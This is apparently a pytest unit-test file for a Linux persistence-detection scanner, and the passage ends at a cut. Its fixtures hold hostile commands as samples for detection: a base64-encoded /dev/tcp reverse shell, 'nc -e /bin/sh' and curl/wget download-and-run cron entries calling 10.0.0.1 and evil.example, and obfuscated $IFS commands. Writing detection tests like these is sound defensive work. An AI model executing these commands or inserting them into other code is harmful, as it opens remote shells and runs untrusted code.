# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#    https://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
"""Targeted unit tests covering edge cases and branch gaps across src/utils/."""

from __future__ import annotations

import base64
import os
from pathlib import Path

from src.utils.linux_analyzer import _parse_min_risk_level
from src.utils.linux_autostart import (
    _extract_target_binary,
    analyze_autostart,
    parse_desktop_entry,
)
from src.utils.linux_cron import analyze_cron
from src.utils.linux_cross_boundary import (
    _detect_config_type,
    _extract_executable_lines,
    analyze_cross_boundary,
    extract_temp_path,
    extract_user_home_path,
)
from src.utils.linux_heuristics import (
    extract_inline_base64,
    has_hidden_path,
    has_obfuscated_command,
)
from src.utils.linux_init import (
    analyze_init,
    inspect_command_indicators,
)
from src.utils.linux_ld_preload import analyze_ld_preload
from src.utils.linux_pam_sudoers import _join_multiline, analyze_pam_sudoers
from src.utils.linux_ssh import (
    analyze_ssh,
    infer_user_from_path,
    parse_authorized_keys_line,
    parse_options_list,
    parse_sshd_line,
)
from src.utils.models import (
    AnalysisTarget,
    Finding,
    ReportMeta,
    RiskLevel,
    _pattern_to_regex,
    safe_read_bytes,
    safe_resolve_symlink,
)
from src.utils.report_generator import (
    format_os_display,
    generate_recommended_actions,
    get_finding_title,
    get_risk_explanation,
)
from src.utils.scoring_engine import (
    _details_signature,
    evaluate_risk_level,
    score_and_rank_findings,
)


def _write(root: Path, rel_path: str, content: str) -> Path:
    """Create a file relative to root, creating parent directories as needed."""
    full = root / rel_path.lstrip("/")
    full.parent.mkdir(parents=True, exist_ok=True)
    full.write_text(content, encoding="utf-8")
    return full


# ---------------------------------------------------------------------------
# linux_ssh.py
# ---------------------------------------------------------------------------


def test_ssh_parse_options_escaped_and_repeated():
    opts = parse_options_list(
        [
            r'command="echo \"hello, world\""',
            'environment="A=1"',
            'environment="B=2"',
            'environment="C=3"',
        ]
    )
    assert opts["command"] == r"echo \"hello, world\""
    assert opts["environment"] == ["A=1", "B=2", "C=3"]


def test_ssh_parse_authorized_keys_line_escaped_and_missing_blob():
    line = r'command="echo \"hi\"" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG1234567890 user@host'
    parsed = parse_authorized_keys_line(line)
    assert parsed is not None
    assert parsed["key_type"] == "ssh-ed25519"
    assert parsed["options"]["command"] == r"echo \"hi\""
    assert parsed["comment"] == "user@host"

    # Key type present with no key blob following
    assert parse_authorized_keys_line("ssh-ed25519") is None


def test_ssh_infer_user_from_path_variants():
    assert infer_user_from_path("/root/.ssh/authorized_keys") == "root"
    assert infer_user_from_path("/etc/ssh/keys/alice") == "alice"
    assert infer_user_from_path("/etc/ssh/authorized_keys") == "unknown"


def test_ssh_parse_sshd_line_variants():
    assert parse_sshd_line('AuthorizedKeysFile="/etc/ssh/keys"') == (
        "AuthorizedKeysFile",
        "/etc/ssh/keys",
    )
    assert parse_sshd_line("PermitRootLogin yes # temporary override") == (
        "PermitRootLogin",
        "yes",
    )
    assert parse_sshd_line("LonelyKeyword") is None


def test_ssh_analyzer_sshd_config_and_custom_patterns(tmp_path: Path):
    # Staged sshd_config via virtual_paths + unreadable sshd_config directory
    staged_cfg = _write(
        tmp_path,
        "staged/sshd_config_backup",
        (
            "AuthorizedKeysCommand none\n"
            "AuthorizedKeysFile .ssh/custom_keys\n"
            "AuthorizedKeysFile /home/alice/my_keys\n"
            "AuthorizedKeysFile %h/.alt_keys\n"
            "AuthorizedKeysFile /etc/ssh/global_keys\n"
        ),
    )
    unreadable_dir = tmp_path / "unreadable_sshd_config"
    unreadable_dir.mkdir()

    # Standard user authorized_keys2 + custom %h + literal custom + loose staged files
    _write(
        tmp_path,
        "home/bob/.ssh/authorized_keys2",
        "# comment line\nmalformed_line\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG1234567890 bob@corp\n",
    )
    _write(
        tmp_path,
        "home/alice/.alt_keys",
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG1234567890 alice@corp\n",
    )
    _write(
        tmp_path,
        "etc/ssh/global_keys",
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG1234567890 ops@corp\n",
    )
    loose_keys = _write(
        tmp_path,
        "staged/loose_authorized_keys",
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG1234567890 loose@corp\n",
    )
    ignored_conf = _write(tmp_path, "staged/authorized_keys.conf", "not a key file\n")
    unreadable_keys = tmp_path / "unreadable_authorized_keys"
    unreadable_keys.mkdir()

    target = AnalysisTarget(
        root_path=str(tmp_path),
        virtual_paths={
            "/staged/sshd_config_backup": str(staged_cfg),
            "/staged/unreadable_sshd_config": str(unreadable_dir),
            "/staged/loose_authorized_keys": str(loose_keys),
            "/staged/authorized_keys.conf": str(ignored_conf),
            "/staged/unreadable_authorized_keys": str(unreadable_keys),
        },
    )

    findings = analyze_ssh(target)
    sshd_findings = [f for f in findings if f.category == "sshd_config_override"]
    key_findings = [f for f in findings if f.category == "ssh_authorized_keys"]

    # /home/alice/my_keys triggers KEYS_FILE_IN_USER_HOME (HIGH)
    assert any(
        "KEYS_FILE_IN_USER_HOME" in f.details.get("flags", [])
        and f.risk_level == RiskLevel.HIGH
        for f in sshd_findings
    )
    # Standard .ssh/custom_keys and AuthorizedKeysCommand none should not emit findings
    assert not any(
        f.details.get("directive") == "AuthorizedKeysCommand" for f in sshd_findings
    )
    assert not any(
        ".ssh/custom_keys" in f.details.get("custom_paths", []) for f in sshd_findings
    )

    # All four valid key files should be scanned, and .conf ignored
    key_paths = {f.path for f in key_findings}
    assert "/home/bob/.ssh/authorized_keys2" in key_paths
    assert "/home/alice/.alt_keys" in key_paths
    assert "/etc/ssh/global_keys" in key_paths
    assert "/staged/loose_authorized_keys" in key_paths
    assert "/staged/authorized_keys.conf" not in key_paths


# ---------------------------------------------------------------------------
# models.py
# ---------------------------------------------------------------------------


def test_models_symlink_loop_and_escape_rejected(tmp_path: Path):
    # Symlink loop exceeding 20 hops
    link_a = tmp_path / "a"
    link_b = tmp_path / "b"
    os.symlink("/b", link_a)
    os.symlink("/a", link_b)
    assert safe_read_bytes(str(tmp_path), "/a") is None

    # Symlink escaping mount root
    escape_link = tmp_path / "escape"
    os.symlink("../../../../etc/passwd", escape_link)
    assert safe_read_bytes(str(tmp_path), "/escape") is None

    # safe_resolve_symlink edge cases: root itself, missing parent, escaping link
    assert safe_resolve_symlink(str(tmp_path), "/") is None
    assert safe_resolve_symlink(str(tmp_path), "/no_such_dir/link") is None
    assert safe_resolve_symlink(str(tmp_path), "/escape") is None


def test_models_pattern_to_regex_wildcards_and_char_classes():
    rx_q = _pattern_to_regex("/etc/rc?.d/*")
    assert rx_q.match("/etc/rc2.d/S99app")
    assert not rx_q.match("/etc/rc10.d/S99app")

    rx_cls = _pattern_to_regex("/etc/rc[0-6].d/S[!0]*.sh")
    assert rx_cls.match("/etc/rc3.d/S10boot.sh")
    assert not rx_cls.match("/etc/rc3.d/S01boot.sh")

    rx_unclosed = _pattern_to_regex("/etc/file[1.conf")
    assert rx_unclosed.match("/etc/file[1.conf")


def test_models_analysis_target_virtual_paths_read_and_symlink(tmp_path: Path):
    d = tmp_path / "adir"
    d.mkdir()
    real_file = _write(tmp_path, "etc/init.d/app", "#!/bin/sh\n")
    link_path = tmp_path / "S99app"
    os.symlink("/etc/init.d/app", link_path)

    target = AnalysisTarget(
        root_path=None,
        virtual_paths={
            "/etc/adir": str(d),
            "/etc/rc2.d/S99app": str(link_path),
            "/etc/init.d/app": str(real_file),
        },
    )

    # Reading a directory via virtual_paths returns None
    assert target.read_bytes("/etc/adir") is None
    # Resolving a symlink via virtual_paths without root_path
    assert target.resolve_symlink("/etc/rc2.d/S99app") == "/etc/init.d/app"


# ---------------------------------------------------------------------------
# linux_cross_boundary.py
# ---------------------------------------------------------------------------


def test_cross_boundary_path_extractors_edge_cases():
    assert extract_user_home_path("bash /home/alice/payload.sh);") == (
        "/home/alice/payload.sh",
        "alice",
    )
    assert extract_user_home_path("echo /home/ only") is None

    assert extract_temp_path("") is None
    assert extract_temp_path("exec /tmp/dropper.bin,") == "/tmp/dropper.bin"
    assert extract_temp_path("cd /tmp") is None


def test_cross_boundary_detect_config_type_all_branches():
    assert _detect_config_type("/etc/sudoers.d/backdoor")[0] == "cross_boundary_sudoers"
    assert _detect_config_type("/etc/pam.d/common-auth")[0] == "cross_boundary_pam"
    assert _detect_config_type("/etc/ld.so.preload")[0] == "cross_boundary_ld_preload"
    assert _detect_config_type("/etc/custom.conf")[0] == "cross_boundary_config"
    assert (
        _detect_config_type("/etc/custom.conf", "custom_cat")[0]
        == "cross_boundary_custom_cat"
    )


def test_cross_boundary_executable_lines_skips_env_assignments():
    lines = _extract_executable_lines(
        "PATH=/usr/local/bin:/usr/bin\nSHELL=/bin/sh\n* * * * * root /tmp/evil.sh\n",
        "/etc/crontab",
    )
    assert lines == ["* * * * * root /tmp/evil.sh"]


def test_cross_boundary_enrichment_and_target_scan_edge_cases(tmp_path: Path):
    # Existing findings with string/tuple flags and raw_content-only paths
    f_home_raw = Finding(
        category="systemd_service",
        risk_level=RiskLevel.MEDIUM,
        technique_id="",
        path="/etc/systemd/system/raw_home.service",
        details={"flags": "SOME_STR_FLAG"},
        raw_content="[Service]\nExecStart=/home/alice/backdoor.sh\n",
    )
    f_tmp_svc = Finding(
        category="systemd_service",
        risk_level=RiskLevel.MEDIUM,
        technique_id="",
        path="/etc/systemd/system/raw_tmp.service",
        details={"flags": ("TUPLE_FLAG",)},
        raw_content="[Service]\nExecStart=/tmp/backdoor.sh\n",
    )
    f_tmp_init = Finding(
        category="sysv_init_script",
        risk_level=RiskLevel.MEDIUM,
        technique_id="",
        path="/etc/init.d/custom_tmp",
        details={"flags": []},
        raw_content="#!/bin/sh\n/dev/shm/implant\n",
    )

    # Target with empty config, comment-only config, and systemd unit with ExecStartPre only
    _write(tmp_path, "etc/cron.d/empty", "")
    _write(tmp_path, "etc/cron.d/comments_only", "# just a comment\n# another\n")
    _write(
        tmp_path,
        "etc/systemd/system/pre_only.service",
        "[Service]\nExecStartPre=/home/bob/pre.sh\n",
    )

    target = AnalysisTarget(root_path=str(tmp_path))
    results = analyze_cross_boundary(
        target=target,
        existing_findings=[f_home_raw, f_tmp_svc, f_tmp_init],
    )

    assert f_home_raw.risk_level == RiskLevel.CRITICAL
    assert f_home_raw.details["target_binary_path"] == "/home/alice/backdoor.sh"
    assert "SOME_STR_FLAG" in f_home_raw.details["flags"]

    assert f_tmp_svc.risk_level == RiskLevel.CRITICAL
    assert f_tmp_svc.technique_id == "T1543.002"
    assert f_tmp_svc.details["service_name"] == "raw_tmp.service"
    assert "TUPLE_FLAG" in f_tmp_svc.details["flags"]

    assert f_tmp_init.risk_level == RiskLevel.CRITICAL
    assert "CROSS_BOUNDARY_TEMP_EXECUTION" in f_tmp_init.details["flags"]

    pre_findings = [
        f for f in results if f.path == "/etc/systemd/system/pre_only.service"
    ]
    assert len(pre_findings) == 1
    assert "exec_start" not in pre_findings[0].details


# ---------------------------------------------------------------------------
# linux_autostart.py
# ---------------------------------------------------------------------------


def test_autostart_helpers_and_decoded_payload_threats(tmp_path: Path):
    assert parse_desktop_entry("\n# comment\n[Desktop Entry]\nName=App\n") == {
        "Name": "App"
    }

    assert _extract_target_binary("") == ""
    assert _extract_target_binary("   ") == ""
    assert _extract_target_binary('"/tmp/unclosed quote') == '"/tmp/unclosed'
    assert _extract_target_binary("env FOO=bar /usr/bin/app") == "/usr/bin/app"
    assert _extract_target_binary("env FOO=bar") == "env"
    assert (
        _extract_target_binary("python3 /home/alice/implant.py")
        == "/home/alice/implant.py"
    )

    assert has_obfuscated_command(r"echo \x62\x61\x73\x68") is True
    assert has_obfuscated_command(r"echo \142\141\163\150") is True
    assert has_obfuscated_command("cat$IFS/etc/passwd") is True
    assert has_obfuscated_command("/usr/bin/normal") is False

    # Base64 payload containing both reverse shell and /tmp execution
    payload = "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1; /tmp/stage2.sh"
    b64 = base64.b64encode(payload.encode()).decode()
    _write(
        tmp_path,
        "home/alice/.config/autostart/b64_evil.desktop",
        f"[Desktop Entry]\nType=Application\nName=Updater\nExec=sh -c 'echo {b64} | base64 -d | sh'\n",
    )
    # Obfuscated command using $IFS without base64
    _write(
        tmp_path,
        "home/alice/.config/autostart/ifs_evil.desktop",
        "[Desktop Entry]\nType=Application\nName=Helper\nExec=/usr/bin/env$IFS/usr/bin/id\n",
    )
    # Unreadable desktop entry (directory)
    unreadable = tmp_path / "home/alice/.config/autostart/bad.desktop"
    unreadable.mkdir(parents=True, exist_ok=True)

    target = AnalysisTarget(
        root_path=str(tmp_path),
        virtual_paths={"/home/alice/.config/autostart/bad.desktop": str(unreadable)},
    )
    findings = analyze_autostart(target)

    by_path = {f.path: f for f in findings}
    b64_f = by_path["/home/alice/.config/autostart/b64_evil.desktop"]
    assert b64_f.risk_level == RiskLevel.CRITICAL
    assert "REVERSE_SHELL_PATTERN" in b64_f.details["flags"]
    assert "EXEC_FROM_TMP_OR_DEV_SHM" in b64_f.details["flags"]

    ifs_f = by_path["/home/alice/.config/autostart/ifs_evil.desktop"]
    assert "OBFUSCATED_COMMAND" in ifs_f.details["flags"]
    assert ifs_f.risk_level == RiskLevel.HIGH


# ---------------------------------------------------------------------------
# scoring_engine.py
# ---------------------------------------------------------------------------


def test_scoring_engine_edge_cases():
    # String flags and non-iterable flags
    f_str_flag = Finding(
        category="systemd_service",
        risk_level=RiskLevel.INFO,
        path="/etc/systemd/system/a.service",
        details={"flags": "REVERSE_SHELL"},
    )
    assert evaluate_risk_level(f_str_flag) == RiskLevel.CRITICAL

    f_int_flag = Finding(
        category="other",
        risk_level=RiskLevel.MEDIUM,
        path="/etc/other",
        details={"flags": 123},
    )
    # Retains existing MEDIUM when no flags match
    assert evaluate_risk_level(f_int_flag) == RiskLevel.MEDIUM

    # /var/spool/cron/root is system path; exec_start in /tmp -> CRITICAL
    f_root_cron = Finding(
        category="cron_job",
        risk_level=RiskLevel.INFO,
        path="/var/spool/cron/root",
        details={"exec_start": "/tmp/run.sh"},
    )
    assert evaluate_risk_level(f_root_cron) == RiskLevel.CRITICAL

    # Category ld_preload_hijack -> CRITICAL
    f_ld = Finding(
        category="ld_preload_hijack", risk_level=RiskLevel.INFO, path="/etc/x"
    )
    assert evaluate_risk_level(f_ld) == RiskLevel.CRITICAL

    # Preserving higher existing risk levels when computed level is lower
    f_high_keep_crit = Finding(
        category="other",
        risk_level=RiskLevel.CRITICAL,
        path="/etc/a",
        details={"flags": ["BASE64_PAYLOAD"]},
    )
    assert evaluate_risk_level(f_high_keep_crit) == RiskLevel.CRITICAL

    f_med_keep_high = Finding(
        category="other",
        risk_level=RiskLevel.HIGH,
        path="/etc/b",
        details={"flags": ["ROOT_AUTHORIZED_KEY"]},
    )
    assert evaluate_risk_level(f_med_keep_high) == RiskLevel.HIGH

    f_info_keep_med = Finding(
        category="other",
        risk_level=RiskLevel.MEDIUM,
        path="/etc/c",
        details={"flags": ["SSH_AUTHORIZED_KEY_PRESENT"]},
    )
    assert evaluate_risk_level(f_info_keep_med) == RiskLevel.MEDIUM

    # Circular dict triggers _details_signature ValueError fallback
    circular: dict[str, object] = {}
    circular["self"] = circular
    sig = _details_signature(circular)
    assert "self" in sig

    # Duplicate findings retain the higher severity one
    dup_low = Finding(
        category="other",
        risk_level=RiskLevel.INFO,
        path="/etc/dup",
        details={"k": "v"},
    )
    dup_high = Finding(
        category="other",
        risk_level=RiskLevel.HIGH,
        path="/etc/dup",
        details={"k": "v"},
    )
    ranked = score_and_rank_findings([dup_low, dup_high])
    assert len(ranked) == 1
    assert ranked[0].risk_level == RiskLevel.HIGH


# ---------------------------------------------------------------------------
# linux_init.py
# ---------------------------------------------------------------------------


def test_init_base64_nested_indicators_and_risk_levels():
    payload = "curl http://evil.example/x.sh | sh; /home/alice/run.sh; /tmp/drop.sh"
    b64 = base64.b64encode(payload.encode()).decode()
    flags, decoded, sus = inspect_command_indicators([f"echo {b64} | base64 -d | sh"])
    assert decoded == payload
    assert "DOWNLOAD_CRADLE" in flags
    assert "SYSTEM_INIT_POINTS_TO_USER_HOME" in flags
    assert "EXEC_FROM_TMP_OR_DEV_SHM" in flags
    assert len(sus) == 1


def test_init_parser_empty_files_and_rc_symlinks(tmp_path: Path):
    # Empty rc.local, empty rc2.d file, empty init.d file
    _write(tmp_path, "etc/rc.local", "")
    _write(tmp_path, "etc/rc2.d/S99empty", "")
    _write(tmp_path, "etc/init.d/empty", "")

    # Symlink in rc2.d pointing to hidden path
    _write(tmp_path, "opt/.hidden/startup.sh", "#!/bin/sh\necho hi\n")
    rc_dir = tmp_path / "etc/rc2.d"
    os.symlink("/opt/.hidden/startup.sh", rc_dir / "S98hidden")

    # Symlink in rc2.d pointing outside init.d to a benign script (no indicators)
    _write(tmp_path, "opt/clean/startup.sh", "#!/bin/sh\necho clean\n")
    os.symlink("/opt/clean/startup.sh", rc_dir / "S97clean")

    target = AnalysisTarget(root_path=str(tmp_path))
    findings = analyze_init(target)

    paths = {f.path for f in findings}
    assert "/etc/rc2.d/S98hidden" in paths
    assert "/etc/rc2.d/S97clean" not in paths
    hidden_f = next(f for f in findings if f.path == "/etc/rc2.d/S98hidden")
    assert "HIDDEN_PATH_EXECUTION" in hidden_f.details["flags"]


# ---------------------------------------------------------------------------
# linux_pam_sudoers.py
# ---------------------------------------------------------------------------


def test_pam_sudoers_multiline_and_edge_cases(tmp_path: Path):
    # Trailing backslash at EOF
    lines = _join_multiline("Defaults env_keep += \\\n")
    assert lines == [(1, "Defaults env_keep +=")]

    # Unreadable sudoers & PAM entries (directories in virtual_paths)
    unreadable_sudoers = tmp_path / "sudoers_dir"
    unreadable_sudoers.mkdir()
    unreadable_pam = tmp_path / "pam_dir"
    unreadable_pam.mkdir()

    # PAM file with unrecognized module_type, short line, unclosed bracket, and hidden path
    _write(
        tmp_path,
        "etc/pam.d/edge",
        (
            "unknown required pam_unix.so\n"
            "auth required\n"
            "auth [default=bad\n"
            "session optional /opt/.hidden/pam_evil.so\n"
        ),
    )

    target = AnalysisTarget(
        root_path=str(tmp_path),
        virtual_paths={
            "/etc/sudoers.d/bad_dir": str(unreadable_sudoers),
            "/etc/pam.d/bad_dir": str(unreadable_pam),
        },
    )
    findings = analyze_pam_sudoers(target)
    assert len(findings) == 1
    assert findings[0].path == "/etc/pam.d/edge"
    assert "HIDDEN_PATH_EXECUTION" in findings[0].details["flags"]
    assert findings[0].details["target_binary_path"] == "/opt/.hidden/pam_evil.so"


# ---------------------------------------------------------------------------
# linux_ld_preload.py
# ---------------------------------------------------------------------------


def test_ld_preload_empty_and_relative_include(tmp_path: Path):
    _write(tmp_path, "etc/ld.so.preload", "")
    _write(
        tmp_path,
        "etc/ld.so.conf",
        "include extra_ld/*.conf\n",
    )
    _write(tmp_path, "etc/extra_ld/empty.conf", "")
    _write(tmp_path, "etc/extra_ld/evil.conf", "/tmp/evil_libs\n")

    target = AnalysisTarget(root_path=str(tmp_path))
    findings = analyze_ld_preload(target)
    assert len(findings) == 1
    assert findings[0].path == "/etc/extra_ld/evil.conf"
    assert "LD_CONF_UNTRUSTED_PATH" in findings[0].details["flags"]


# ---------------------------------------------------------------------------
# linux_analyzer.py & linux_heuristics.py
# ---------------------------------------------------------------------------


def test_linux_analyzer_risk_helpers():
    assert _parse_min_risk_level(None) is None


def test_linux_heuristics_edge_cases():
    from src.utils.linux_heuristics import extract_executed_temp_path

    # Decoder present but no decodable base64 payload
    assert extract_inline_base64("base64 -d /tmp/file.b64") == (None, None)
    assert has_hidden_path("") is False
    assert has_hidden_path("'/tmp/.secret_payload") is True
    assert extract_executed_temp_path("# comment /tmp/x\n") is None
    assert (
        extract_executed_temp_path("LD_PRELOAD=/tmp/hook.so /usr/bin/id")
        == "/tmp/hook.so"
    )
    assert (
        extract_executed_temp_path("alice ALL=(root) /usr/bin/id, /tmp/evil.sh")
        == "/tmp/evil.sh"
    )
    assert extract_executed_temp_path("FOO=bar\n") is None
    assert extract_executed_temp_path('/bin/sh -c "/tmp/run.sh"') == "/tmp/run.sh"
    assert extract_executed_temp_path('/bin/sh -c "mktemp /tmp/x"') is None
    assert (
        extract_executed_temp_path("python3 '/tmp/my script.py'") == "/tmp/my script.py"
    )


# ---------------------------------------------------------------------------
# report_generator.py
# ---------------------------------------------------------------------------


def test_report_generator_titles_explanations_and_recommendations():
    assert format_os_display("freebsd") == "Freebsd"

    f_desc = Finding(
        category="other",
        path="/etc/x",
        details={
            "description": "Custom description title",
            "explanation": "Custom exp",
        },
    )
    assert get_finding_title(f_desc) == "Custom description title"
    assert get_risk_explanation(f_desc) == "Custom exp"

    assert (
        get_finding_title(
            Finding(
                category="cross_boundary_shell",
                risk_level=RiskLevel.CRITICAL,
                path="/etc/profile.d/rc-env.sh",
            )
        )
        == "Global Shell Profile Points to User Home Directory"
    )
    assert (
        get_finding_title(
            Finding(
                category="ld_so_conf_hijack",
                risk_level=RiskLevel.HIGH,
                path="/etc/ld.so.conf",
            )
        )
        == "Non-Standard Dynamic Linker Library Path"
    )
    assert (
        get_finding_title(
            Finding(
                category="systemd_service",
                risk_level=RiskLevel.HIGH,
                path="/etc/systemd/system/a.service",
                details={"flags": ["BASE64_PAYLOAD"]},
            )
        )
        == "Systemd Service with Encoded Payload"
    )
    assert (
        get_finding_title(
            Finding(
                category="rc_local_script",
                risk_level=RiskLevel.MEDIUM,
                path="/etc/rc.local",
            )
        )
        == "Suspicious RC Local Startup Script"
    )
    assert (
        get_finding_title(
            Finding(
                category="sysv_init_script",
                risk_level=RiskLevel.MEDIUM,
                path="/etc/init.d/x",
            )
        )
        == "Suspicious SysV Init Script"
    )

    assert "non-standard library search path" in get_risk_explanation(
        Finding(category="ld_so_conf_hijack", path="/etc/ld.so.conf")
    )
    assert "Legacy boot startup script" in get_risk_explanation(
        Finding(category="rc_local_script", path="/etc/rc.local")
    )

    # Recommendations using exec_start fallback and empty analysis_timestamp
    meta_no_ts = ReportMeta(os="linux", hostname="host1", analysis_timestamp="")
    f_exec = Finding(
        category="shell_rc_injection",
        risk_level=RiskLevel.HIGH,
        path="/home/alice/.bashrc",
        details={
            "exec_start": "/tmp/implant --daemon",
            "user": "alice",
            "flags": ["BASE64_PAYLOAD"],
        },
    )
    recs = generate_recommended_actions(meta_no_ts, [f_exec])
    assert any("/tmp/implant" in r for r in recs)
    assert any("associated with user `alice`" in r for r in recs)


# ---------------------------------------------------------------------------
# linux_cron.py
# ---------------------------------------------------------------------------


def test_cron_malformed_lines_and_unreadable_entries(tmp_path: Path):
    _write(
        tmp_path,
        "etc/crontab",
        "@reboot\n* * *\n* * * * * root /usr/bin/ok\n",
    )
    _write(
        tmp_path,
        "etc/anacrontab",
        "incomplete line\n1 5 cron.daily /usr/bin/run-parts /etc/cron.daily\n",
    )
    _write(
        tmp_path,
        "var/spool/cron/crontabs/alice",
        "# user crontab comment\nMAILTO=alice\n* * * * * /usr/bin/check\n",
    )

    # Unreadable directories mapped into cron paths
    bad_dir = tmp_path / "bad_cron_dir"
    bad_dir.mkdir()
    target = AnalysisTarget(
        root_path=str(tmp_path),
        virtual_paths={
            "/etc/cron.d/bad_dir": str(bad_dir),
            "/var/spool/cron/crontabs/bad_dir": str(bad_dir),
            "/etc/cron.daily/bad_dir": str(bad_dir),
        },
    )
    findings = analyze_cron(target)
    paths = {f.path for f in findings}
    assert "/etc/crontab" in paths
    assert "/etc/anacrontab" in paths
    assert "/var/spool/cron/crontabs/alice" in paths


# ---------------------------------------------------------------------------
# Round 12 regression tests
# ---------------------------------------------------------------------------


def test_archive_extracted_relative_original_path_routes_via_heuristics(tmp_path: Path):
    """Archive-extracted files with flat or folder-wrapped original_path fall through to filename/content heuristics."""
    from src.utils.target_resolver import infer_virtual_path_for_standalone_file

    cron_phys = tmp_path / "uuid-1"
    cron_phys.write_text("0 * * * * nc -e /bin/sh 10.0.0.1 4444\n", encoding="utf-8")
    assert (
        infer_virtual_path_for_standalone_file(
            {
                "original_path": "crontab",
                "path": str(cron_phys),
            }
        )
        == "/etc/crontab"
    )
    assert (
        infer_virtual_path_for_standalone_file(
            {
                "original_path": "triage_bundle/.bashrc",
                "display_name": ".bashrc",
                "path": str(cron_phys),
            }
        )
        == "/home/unknown/.bashrc"
    )
    # Unrecognized relative original_path preserves normalized original_path fallback
    plain_phys = tmp_path / "uuid-2"
    plain_phys.write_text("hello world\n", encoding="utf-8")
    assert (
        infer_virtual_path_for_standalone_file(
            {
                "original_path": "bundle/notes.txt",
                "display_name": "notes.txt",
                "path": str(plain_phys),
            }
        )
        == "/bundle/notes.txt"
    )


def test_userless_crontab_path_commands_not_eaten_as_username(tmp_path: Path):
    """Userless crontab lines running PATH binaries (nc, curl, @reboot) keep full command and risk level."""
    _write(
        tmp_path,
        "etc/crontab",
        (
            "0 * * * * nc -e /bin/sh 10.0.0.1 4444\n"
            "5 * * * * curl -fsSL http://10.0.0.1/p.sh | sh\n"
            "@reboot wget http://10.0.0.1/a.sh -O /tmp/a.sh\n"
        ),
    )
    target = AnalysisTarget(root_path=str(tmp_path))
    findings = analyze_cron(target)
    assert len(findings) == 3

    by_sched = {f.details["schedule"]: f for f in findings}
    f_nc = by_sched["0 * * * *"]
    assert f_nc.details["user"] == "root"
    assert f_nc.details["command"] == "nc -e /bin/sh 10.0.0.1 4444"
    assert f_nc.risk_level == RiskLevel.CRITICAL
    assert "REVERSE_SHELL_PATTERN" in f_nc.details["flags"]

    f_curl = by_sched["5 * * * *"]
    assert f_curl.details["user"] == "root"
    assert f_curl.details["command"].startswith("curl -fsSL")
    assert f_curl.risk_level == RiskLevel.HIGH
    assert "DOWNLOAD_CRADLE" in f_curl.details["flags"]

    f_reboot = by_sched["@reboot"]
    assert f_reboot.details["user"] == "root"
    assert f_reboot.details["command"].startswith("wget ")


def test_cross_boundary_symlink_target_and_profile_rc_classification(tmp_path: Path):
    """Cross-boundary correlation inspects symlink_target and classifies /etc/profile.d/rc* as cross_boundary_shell."""
    rc3_dir = tmp_path / "etc/rc3.d"
    rc3_dir.mkdir(parents=True)
    os.symlink("../../tmp/persist.sh", rc3_dir / "S99tmp")
    _write(tmp_path, "tmp/persist.sh", "#!/bin/sh\n/usr/bin/id\n")
    _write(tmp_path, "etc/profile.d/rc-env.sh", "/home/alice/hook.sh\n")

    target = AnalysisTarget(root_path=str(tmp_path))
    init_findings = analyze_init(target)
    from src.utils.linux_shell_profiles import analyze_shell_profiles

    shell_findings = analyze_shell_profiles(target)
    correlated = analyze_cross_boundary(
        target=target, existing_findings=[*init_findings, *shell_findings]
    )
    by_path = {f.path: f for f in correlated}

    assert by_path["/etc/rc3.d/S99tmp"].category == "cross_boundary_init"
    assert by_path["/etc/rc3.d/S99tmp"].risk_level == RiskLevel.CRITICAL
    assert by_path["/etc/profile.d/rc-env.sh"].category == "cross_boundary_shell"
    assert by_path["/etc/profile.d/rc-env.sh"].risk_level == RiskLevel.CRITICAL


def test_systemd_and_cron_symlinks_to_absent_tmpfs_and_user_home(tmp_path: Path):
    """Dangling symlinks to /dev/shm and system unit symlinks to /home/<user> are flagged CRITICAL."""
    from src.utils.linux_systemd import analyze_systemd, extract_binary_and_script

    # Unclosed quote & ~user branch coverage in linux_systemd
    assert extract_binary_and_script('/bin/sh -c "unclosed')[0] == "/bin/sh"

    cron_hourly = tmp_path / "etc/cron.hourly"
    cron_hourly.mkdir(parents=True)
    os.symlink("/dev/shm/payload.sh", cron_hourly / "shm_job")
    os.symlink("/dev/null", cron_hourly / "masked_job")

    sysd_dir = tmp_path / "etc/systemd/system"
    sysd_dir.mkdir(parents=True)
    os.symlink("/dev/shm/shm.service", sysd_dir / "shm.service")
    os.symlink("/dev/null", sysd_dir / "masked.service")

    _write(
        tmp_path,
        "home/alice/helper.service",
        "[Service]\nExecStart=/usr/bin/id\n",
    )
    os.symlink("/home/alice/helper.service", sysd_dir / "helper.service")
    _write(
        tmp_path,
        "etc/systemd/system/tilde.service",
        "[Service]\nExecStart=~bob/run.sh\n",
    )

    target = AnalysisTarget(root_path=str(tmp_path))
    cron_findings = analyze_cron(target)
    assert [f.path for f in cron_findings] == ["/etc/cron.hourly/shm_job"]
    assert cron_findings[0].risk_level == RiskLevel.CRITICAL
    assert "EXEC_FROM_TMP_OR_DEV_SHM" in cron_findings[0].details["flags"]

    sysd_findings = {f.path: f for f in analyze_systemd(target)}
    assert "/etc/systemd/system/masked.service" not in sysd_findings
    assert (
        sysd_findings["/etc/systemd/system/shm.service"].risk_level
        == RiskLevel.CRITICAL
    )
    assert (
        sysd_findings["/etc/systemd/system/helper.service"].category
        == "cross_boundary_systemd"
    )
    assert (
        sysd_findings["/etc/systemd/system/helper.service"].risk_level
        == RiskLevel.CRITICAL
    )
    assert (
        sysd_findings["/etc/systemd/system/helper.service"].details[
            "target_binary_owner"
        ]
        == "alice"
    )
    assert (
        sysd_findings["/etc/systemd/system/tilde.service"].details[
            "target_binary_owner"
        ]
        == "bob"
    )


def test_ssh_custom_authorized_keys_percent_u_dir_and_relative_path(tmp_path: Path):
    """Custom AuthorizedKeysFile extracts %u directory user and expands relative paths under %h."""
    from src.utils.linux_ssh import analyze_ssh

    key_line = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIG1234567890abcdef operator@corp\n"
    _write(
        tmp_path,
        "etc/ssh/sshd_config",
